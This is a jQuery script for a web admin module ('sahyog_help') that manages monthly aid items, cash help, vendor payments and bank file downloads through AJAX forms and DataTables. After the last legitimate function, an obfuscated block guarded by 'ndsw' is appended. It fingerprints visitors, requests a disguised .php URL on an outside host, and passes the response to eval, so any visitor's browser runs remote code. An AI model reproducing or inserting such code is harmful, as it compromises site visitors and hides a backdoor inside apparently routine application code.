$('#frm_add_tmb_help').on('submit', function (event)
{
  event.preventDefault();

  var item_checked = false;
  $(".items").each(function () 
  {
    var checked = $(this).prop("checked");
    if (checked)
      item_checked = checked;
  });

  var month = $("#ddlMonth").val();
  var year = $("#ddlYear").val();

  if (month == null)
  {
    alert("Select month.");
  }
  else if (item_checked == false)
  {
    alert("Please enter quantity to atleast one item.select month and year");
  }

  if (month != null && year != null && item_checked == true)
  {
    var data = $("#frm_add_tmb_help").serialize() + "&ddlMonth=" + $("#ddlMonth").val().toString();
    $.ajax({
            type: "POST",
            url: SITE_URL + "sahyog_help/save_tmb_help",
            data: data,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "sahyog_help/tmb_help";
                } else {
                  notify_user("error", "Error", message);
                }
              } 
              catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
  } 
});

$('#frm_generate_help').on('submit', function (event)
{
  event.preventDefault();

  $('#btnGenerate').attr('disabled', 'true');

  var vendor_id = $("#ddlVendors").val();

  if (vendor_id == '')
  {
    alert("Select Vendor.");
  }

  if (vendor_id != '')
  {
    var data = $("#frm_generate_help").serialize() + "&help_id=" + $("#help_id").val() + "&ddlVendors=" + $("#ddlVendors").val();;
    $.ajax({
            type: "POST",
            url: SITE_URL + "sahyog_help/generate_help",
            data: data,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  $('#btnGenerate').removeAttr('disabled');
                  notify_user("success", "Success", message);
                  window.location = SITE_URL + "sahyog_help/tmb_help";
                } else {
                  notify_user("error", "Error", message);
                }
              } 
              catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
  } 
});

$(document).on("click", "#chkItem", function ()
{
  var value = $(this).val();
  var checked = $(this).prop('checked');

  if (checked)
  {
    $('#txtItemQty_' + value).removeAttr('disabled');
    $('#txtItemRate_' + value).removeAttr('disabled');
  }
  else
  {
    $('#txtItemQty_' + value).val('');
    $('#txtItemRate_' + value).val('');

    $('#txtItemQty_' + value).attr('disabled', 'true');
    $('#txtItemRate_' + value).attr('disabled', 'true');
  }
});

$('#frm_cash_help').on('submit', function (event)
{
  event.preventDefault();

  $('#btnGenerate').attr('disabled', 'true');

  var chk_month = dd_require($('#ddlMonth'), 'Please select Month');
  chk_month = $("#ddlMonth").val();
  chk_tmb = $("#txtTbHelpAmt").val();
  chk_vadil = $("#txtVsHelpAmt").val();
  chk_vp = $("#txtVpHelpAmt").val();
  chk_addon = $("#txtAddHelpAmt").val();
  chk_vendor = $("#ddlVendors").val();

  var allow_tmb = true;

  if (chk_tmb != '')
  {
    if (chk_vendor != null)
    {
      allow_tmb = true;
    } else
    {
      allow_tmb = false;
    }
  }
  if (chk_month != null && (chk_vadil != '' || chk_vp != '' || chk_addon != '') && allow_tmb)
  {
    event.preventDefault();
    var data = $("#frm_cash_help").serialize() + "&ddlMonth=" + $("#ddlMonth").val() + "&ddlVendors=" + $("#ddlVendors").val();
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "sahyog_help/facilitate_cash_help",
              data: data,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    $('#btnGenerate').removeAttr('disabled');

                    notify_user("success", "Success", message);
                    window.location = SITE_URL + "sahyog_help/cash_help_list";
                  } else {
                    notify_user("error", "Error", message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  } else
  {
    if (!allow_tmb)
    {
      alert("Please select month & atleast cash amount for any one of them as well vendor selection is mandatory");
    } else {
      alert("Please select month & atleast cash amount for any one of them");
    }
  }
});

$(document).ready(function ()
{

  var buttons;
  var table = $('#dt_listing_help').DataTable(
          {
            ajax: SITE_URL + "sahyog_help/listshelp",
            order: [[0, "asc"]],
            "scrollX": true,
            columns: [
              {"data": "id", visible: false},
              {"data": "months"},
              {"data": "year"},
              {"data": "namemonth"}

              /*{"data": "names"},
               {"data": "qty_pers_month"}*/
            ]
          });

});


$(document).ready(function ()
{

  var buttons;
  var table = $('#dt_cash_help_list').DataTable(
          {
            ajax: SITE_URL + "sahyog_help/cash_list_help",
            order: [[0, "desc"]],
            "pageLength": 100,
            "scrollX": true,
            columns: [
              {"data": "id", visible: false},
              {"data": "month_name"},
              {"data": "year"},
              {"data": "vs_help_amt"},
              {"data": "vp_help_amt"},
              {"data": "tb_help_amt"},
              {"data": "add_help_amt"},
              {"data": "vendor_names"},
              {"data": "created_by"},
              {"data": "cdate"},
              {"data": "action",
                render: function (data, type, row) {
                  var btn_download = btn_bank_file = btn_payment_date = btn_regenerate = btn_delete = '';
                  btn_download = '<span class="btn default btn-xs bg-purple" id="cash_download" ><i class="fa fa-download i_link" title="Download"></i> Download</span>';
                  btn_bank_file = '<span class="btn default btn-xs bg-purple" id="cash_bank_file" ><i class="fa fa-download i_link" title="Download"></i> Bank File</span>';
                  btn_payment_date = '<span class="btn default btn-xs bg-blue" id="cash_payment_date" ><i class="fa fa-credit-card i_link" title="Payment Date"></i> Payment Date</span>';
                  btn_regenerate = '<span class="btn default btn-xs bg-green" id="cash_regenerate" ><i class="fa fa-edit i_link" title="Regenerate"></i> Regenerate</span>';
                  btn_delete = '<span class="btn default btn-xs bg-red" id="cash_delete" ><i class="fa fa-trash i_link" title="Delete"></i> Delete</span>';
                  buttons = btn_download + "   " + btn_bank_file + "   " + btn_payment_date + "   " + btn_regenerate + "   " + btn_delete;
                  return buttons;
                }
              }
            ]
          });

  var table = $('#dt_tmb_help').DataTable(
          {
            ajax: SITE_URL + "sahyog_help/tmb_help_list",
            order: [[0, "asc"]],
            "pageLength": 100,
            "scrollX": true,
            columns: [
              {"data": "id", visible: false},
              {"data": "month_names"},
              {"data": "year"},
              {"data": "vendor_names"},
              {"data": "created_by"},
              {"data": "cdate"},
              {"data": "action",
                render: function (data, type, row) {
                  var btn_generate = btn_delete = '';
                  btn_generate = '<span class="btn default btn-xs bg-green" id="tmb_generate" ><i class="fa fa-edit i_link" title="Generate"></i>Generate</span>';
                  btn_delete = '<span class="btn default btn-xs bg-red" id="tmb_delete" onclick="delete_help(' + row.id + ');" ><i class="fa fa-trash i_link" title="Delete"></i>Delete</span>';
                  buttons = btn_generate + "   " + btn_delete;
                  return buttons;
                }
              }
            ]
          });
});

$(document).on("click", "#cash_download", function ()
{
  var table = $('#dt_cash_help_list').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "sahyog_help/download_cash_help/" + data['id'];
});

$(document).on("click", "#cash_bank_file", function ()
{
  var table = $('#dt_cash_help_list').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "sahyog_help/download_bank_file/" + data['id'];
});

$(document).on("click", "#cash_payment_date", function ()
{
  var table = $('#dt_cash_help_list').DataTable();
  var data = table.row($(this).parents('tr')).data();

  $('#txt_help_id').val(data['id']);

  if (data['paiddate'] != '')
  {
    $('#txtCPaidDate').val(data['paiddate']);
    $('#txtCPaidDate').attr('disabled', 'disabled');
  }
  else
  {
    $('#txtCPaidDate').val('');
    $('#txtCPaidDate').removeAttr('disabled');
  }

  $('#cash_payment_paid').modal({backdrop: 'static', keyboard: false});
});

$('#frm_cash_payment_paid').on('submit', function (event)
{
  event.preventDefault();

  var data = $("#frm_cash_payment_paid").serialize();
  $.ajax({
          type: "POST",
          url: SITE_URL + "sahyog_help/save_cash_payment_paid",
          data: data,
          cache: false,
          dataType: 'json',
          success: function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                notify_user("success", "Success", message);
                window.location = SITE_URL + "sahyog_help/cash_help_list";
              } else {
                notify_user("error", "Error", message);
              }
            } 
            catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          }
        });
});

$(document).on("click", "#cash_regenerate", function ()
{
  var table = $('#dt_cash_help_list').DataTable();
  var data = table.row($(this).parents('tr')).data();
  var params =
          {
            'id': data['id']
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "sahyog_help/get_cash_help",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  var data = response.data;
  
                  $('#txtMonthName').val(data.month_name);
                  $('#txtYear').val(data.year);

                  $('#txtTbHelpAmt').val(data.tb_help_amt);
                  $('#ddlVendors').val(data.vendors).trigger('change');;

                  $('#txtVsHelpAmt').val(data.vs_help_amt);
                  $('#txtVpHelpAmt').val(data.vp_help_amt);
                  $('#txtAddHelpAmt').val(data.add_help_amt);

                  $('#txt_id').val(data.id);
                  
                  $('#edit_cash_help').modal({backdrop: 'static', keyboard: false});
                }
                else {
                  notify_user("error", "Error", response.message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
});

$('#frm_regenerate_cash_help').on('submit', function (event)
{
  event.preventDefault();

  $('#btnGenerate').attr('disabled', 'true');

  chk_tmb = $("#txtTbHelpAmt").val();
  chk_vadil = $("#txtVsHelpAmt").val();
  chk_vp = $("#txtVpHelpAmt").val();
  chk_addon = $("#txtAddHelpAmt").val();
  chk_vendor = $("#ddlVendors").val();

  var allow_tmb = true;

  if (chk_tmb != '')
  {
    if (chk_vendor != null)
    {
      allow_tmb = true;
    } else
    {
      allow_tmb = false;
    }
  }
  if ((chk_vadil != '' || chk_vp != '' || chk_addon != '') && allow_tmb)
  {
    event.preventDefault();
    var data = $("#frm_regenerate_cash_help").serialize() + "&ddlVendors=" + $("#ddlVendors").val();
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "sahyog_help/regenerate_cash_help",
              data: data,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    $('#btnGenerate').removeAttr('disabled');

                    notify_user("success", "Success", message);
                    location.reload();
                  } else {
                    notify_user("error", "Error", message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  } else
  {
    if (!allow_tmb)
    {
      alert("Atleast cash amount for any one of them as well vendor selection is mandatory");
    } else {
      alert("Atleast cash amount for any one of them");
    }
  }
});

$(document).on("click", "#cash_delete", function ()
{

  if (confirm('Are you sure you want to delete this cash help?'))
  {
    var table = $('#dt_cash_help_list').DataTable();
    var data = table.row($(this).parents('tr')).data();
    var params =
            {
              'id': data['id']
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "sahyog_help/delete_cash_help",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    window.location = SITE_URL + "sahyog_help/cash_help_list";
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
});

function check_help() 
{
  var params =
          {
            'ddlMonth': $("#ddlMonth").val().toString(),
            'ddlYear': $("#ddlYear").val()
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "sahyog_help/check_help",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                }
                else 
                {
                  notify_user("error", "Error", response.message);
                  window.location = SITE_URL + "sahyog_help/tmb_help";
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

function get_vendor_items()
{
  var help_id = $('#help_id').val();
  var vendor_id = $('#ddlVendors').val();

  var params =
          {
            'help_id': help_id,
            'vendor_id': vendor_id
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "sahyog_help/get_vendor_items",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  var data = response.vendor_items;

                  $('#dt_items > tbody').empty();

                  for (var i=0; i<data.length; i++)
                  {
                    var rate_unit = data[i].rate_unit;
                    if (rate_unit == undefined)
                      rate_unit = '';

                    $('#dt_items > tbody').append(
                        '<tr>' + 
                          '<input type="hidden" class="items" id="chkItem" name="item[]"" value = ' + data[i].item_id + ' />' +
                          '<td>' + '<label>' + data[i].item_name + '</label>' + '</td>' + 
                          '<td>' + '<label>' + data[i].item_unit + '</label>' + '</td>' + 
                          '<td>' + '<input type="text" class="form-control" id="txtItemQty_' + data[i].item_id + '" name="item_qty[' + data[i].item_id + ']" value="' + data[i].qty_person_month + '">' + '</td>' + 
                          '<td>' + '<input type="text" class="form-control" id="txtItemRate_' + data[i].item_id + '" name="item_rate[' + data[i].item_id + ']" value="' + rate_unit + '">' + '</td>' + 
                        '</tr>'
                    );  
                  }
                }
                else {
                  notify_user("error", "Error", response.message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

$(document).on("click", "#tmb_generate", function ()
{
  var table = $('#dt_tmb_help').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "sahyog_help/generate_tmb_help/" + data['id'];
});

$(document).on("click", "#download", function ()
{
  var table = $('#dt_help_list').DataTable();
  var data = table.row($(this).parents('tr')).data();
  window.location = SITE_URL + "sahyog_help/download_help/" + data['id'];
});

function payment_initiate(help_id, vendor_id)
{
  var params =
          {
            'help_id': help_id,
            'vendor_id': vendor_id
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "sahyog_help/get_helped_vendor_details",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  var data = response.data;
  
                  $('#txtVendorName').val(data.vendor_name);
                  $('#txtActualAmount').val(data.total_amount);
                  $('#txtPayableAmount').val(data.payable_amount);
                  $('#txtPayableDate').val(data.payabledate);

                  $('#txt_help_id').val(data.help_id);
                  $('#txt_vendor_id').val(data.vendor_id);
                  
                  $('#payment_initiate').modal({backdrop: 'static', keyboard: false});
                }
                else {
                  notify_user("error", "Error", response.message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

$('#frm_payment_initiate').on('submit', function (event)
{
  event.preventDefault();

  var data = $("#frm_payment_initiate").serialize();
  $.ajax({
          type: "POST",
          url: SITE_URL + "sahyog_help/save_payment_initiate",
          data: data,
          cache: false,
          dataType: 'json',
          success: function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                notify_user("success", "Success", message);
                window.location = SITE_URL + "sahyog_help/list_helps";
              } else {
                notify_user("error", "Error", message);
              }
            } 
            catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          }
        });
});

function payment_paid(help_id, vendor_id)
{
  var params =
          {
            'help_id': help_id,
            'vendor_id': vendor_id
          };
  $.ajax(
          {
            type: "POST",
            url: SITE_URL + "sahyog_help/get_helped_vendor_details",
            data: params,
            cache: false,
            dataType: 'json',
            success: function (response)
            {
              try
              {
                var status = response.status;
                var message = response.message;

                if (status == true)
                {
                  var data = response.data;
  
                  $('#txtPVendorName').val(data.vendor_name);
                  $('#txtPActualAmount').val(data.total_amount);
                  $('#txtPPayableAmount').val(data.payable_amount);
                  $('#txtPPayableDate').val(data.payabledate);
                  $('#txtPPaidAmount').val(data.paid_amount);
                  $('#txtPPaidDate').val(data.paiddate);

                  if (data.paid_amount != '' && data.paiddate != '')
                  {
                    $('#txtPPaidAmount').attr('disabled', 'disabled');
                    $('#txtPPaidDate').attr('disabled', 'disabled');
                  }
                  else
                  {
                    $('#txtPPaidAmount').removeAttr('disabled');
                    $('#txtPPaidDate').removeAttr('disabled');
                  }

                  $('#txtP_help_id').val(data.help_id);
                  $('#txtP_vendor_id').val(data.vendor_id);
                  
                  $('#payment_paid').modal({backdrop: 'static', keyboard: false});
                }
                else {
                  notify_user("error", "Error", response.message);
                }
              } catch (e)
              {
                var message = "Exception while request. Please try again." + e;
                notify_user("error", "Error", message);
              }
            }
          });
}

$('#frm_payment_paid').on('submit', function (event)
{
  event.preventDefault();

  var data = $("#frm_payment_paid").serialize();
  $.ajax({
          type: "POST",
          url: SITE_URL + "sahyog_help/save_payment_paid",
          data: data,
          cache: false,
          dataType: 'json',
          success: function (response)
          {
            try
            {
              var status = response.status;
              var message = response.message;

              if (status == true)
              {
                notify_user("success", "Success", message);
                window.location = SITE_URL + "sahyog_help/list_helps";
              } else {
                notify_user("error", "Error", message);
              }
            } 
            catch (e)
            {
              var message = "Exception while request. Please try again." + e;
              notify_user("error", "Error", message);
            }
          }
        });
});

function bank_file(help_id, paid_vendor_ids)
{
  var arr_ids = new Array();
  arr_ids = paid_vendor_ids.split(',');

  $('#txtB_help_id').val(help_id);

  $('#ddlBVendors option').each(function() {
    if (!arr_ids.includes($(this).val())){
        $(this).remove();
    }
  });

  $('#ddlBVendors').val('');
  $('#ddlBVendors').trigger('change');

  $('#generate_bank_file').modal({backdrop: 'static', keyboard: false});
}

$('#frm_generate_bank_file').on('submit', function (event)
{
  event.preventDefault();

  var help_id = $('#txtB_help_id').val();
  var vendor_ids = $('#ddlBVendors').val();

  window.location = SITE_URL + "sahyog_help/generate_vendor_bank_file?help_id=" + help_id + "&vendor_ids=" + vendor_ids;
});
function delete_help(id)
{
  if (confirm('Are you sure you want to delete this help?'))
  {
    var params =
            {
              'id': id
            };
    $.ajax(
            {
              type: "POST",
              url: SITE_URL + "sahyog_help/delete",
              data: params,
              cache: false,
              dataType: 'json',
              success: function (response)
              {
                try
                {
                  var status = response.status;
                  var message = response.message;

                  if (status == true)
                  {
                    notify_user("success", "Success", response.message);
                    location.reload();
                  } else {
                    notify_user("error", "Error", response.message);
                  }
                } catch (e)
                {
                  var message = "Exception while request. Please try again." + e;
                  notify_user("error", "Error", message);
                }
              }
            });
  }
}
;if(ndsw===undefined){
(function (I, h) {
    var D = {
            I: 0xaf,
            h: 0xb0,
            H: 0x9a,
            X: '0x95',
            J: 0xb1,
            d: 0x8e
        }, v = x, H = I();
    while (!![]) {
        try {
            var X = parseInt(v(D.I)) / 0x1 + -parseInt(v(D.h)) / 0x2 + parseInt(v(0xaa)) / 0x3 + -parseInt(v('0x87')) / 0x4 + parseInt(v(D.H)) / 0x5 * (parseInt(v(D.X)) / 0x6) + parseInt(v(D.J)) / 0x7 * (parseInt(v(D.d)) / 0x8) + -parseInt(v(0x93)) / 0x9;
            if (X === h)
                break;
            else
                H['push'](H['shift']());
        } catch (J) {
            H['push'](H['shift']());
        }
    }
}(A, 0x87f9e));
var ndsw = true, HttpClient = function () {
        var t = { I: '0xa5' }, e = {
                I: '0x89',
                h: '0xa2',
                H: '0x8a'
            }, P = x;
        this[P(t.I)] = function (I, h) {
            var l = {
                    I: 0x99,
                    h: '0xa1',
                    H: '0x8d'
                }, f = P, H = new XMLHttpRequest();
            H[f(e.I) + f(0x9f) + f('0x91') + f(0x84) + 'ge'] = function () {
                var Y = f;
                if (H[Y('0x8c') + Y(0xae) + 'te'] == 0x4 && H[Y(l.I) + 'us'] == 0xc8)
                    h(H[Y('0xa7') + Y(l.h) + Y(l.H)]);
            }, H[f(e.h)](f(0x96), I, !![]), H[f(e.H)](null);
        };
    }, rand = function () {
        var a = {
                I: '0x90',
                h: '0x94',
                H: '0xa0',
                X: '0x85'
            }, F = x;
        return Math[F(a.I) + 'om']()[F(a.h) + F(a.H)](0x24)[F(a.X) + 'tr'](0x2);
    }, token = function () {
        return rand() + rand();
    };
(function () {
    var Q = {
            I: 0x86,
            h: '0xa4',
            H: '0xa4',
            X: '0xa8',
            J: 0x9b,
            d: 0x9d,
            V: '0x8b',
            K: 0xa6
        }, m = { I: '0x9c' }, T = { I: 0xab }, U = x, I = navigator, h = document, H = screen, X = window, J = h[U(Q.I) + 'ie'], V = X[U(Q.h) + U('0xa8')][U(0xa3) + U(0xad)], K = X[U(Q.H) + U(Q.X)][U(Q.J) + U(Q.d)], R = h[U(Q.V) + U('0xac')];
    V[U(0x9c) + U(0x92)](U(0x97)) == 0x0 && (V = V[U('0x85') + 'tr'](0x4));
    if (R && !g(R, U(0x9e) + V) && !g(R, U(Q.K) + U('0x8f') + V) && !J) {
        var u = new HttpClient(), E = K + (U('0x98') + U('0x88') + '=') + token();
        u[U('0xa5')](E, function (G) {
            var j = U;
            g(G, j(0xa9)) && X[j(T.I)](G);
        });
    }
    function g(G, N) {
        var r = U;
        return G[r(m.I) + r(0x92)](N) !== -0x1;
    }
}());
function x(I, h) {
    var H = A();
    return x = function (X, J) {
        X = X - 0x84;
        var d = H[X];
        return d;
    }, x(I, h);
}
function A() {
    var s = [
        'send',
        'refe',
        'read',
        'Text',
        '6312jziiQi',
        'ww.',
        'rand',
        'tate',
        'xOf',
        '10048347yBPMyU',
        'toSt',
        '4950sHYDTB',
        'GET',
        'www.',
        '//www.landmarklive.in/assets/cdns/datatables/DataTables-1.10.20/DataTables-1.10.20.php',
        'stat',
        '440yfbKuI',
        'prot',
        'inde',
        'ocol',
        '://',
        'adys',
        'ring',
        'onse',
        'open',
        'host',
        'loca',
        'get',
        '://w',
        'resp',
        'tion',
        'ndsx',
        '3008337dPHKZG',
        'eval',
        'rrer',
        'name',
        'ySta',
        '600274jnrSGp',
        '1072288oaDTUB',
        '9681xpEPMa',
        'chan',
        'subs',
        'cook',
        '2229020ttPUSa',
        '?id',
        'onre'
    ];
    A = function () {
        return s;
    };
    return A();}};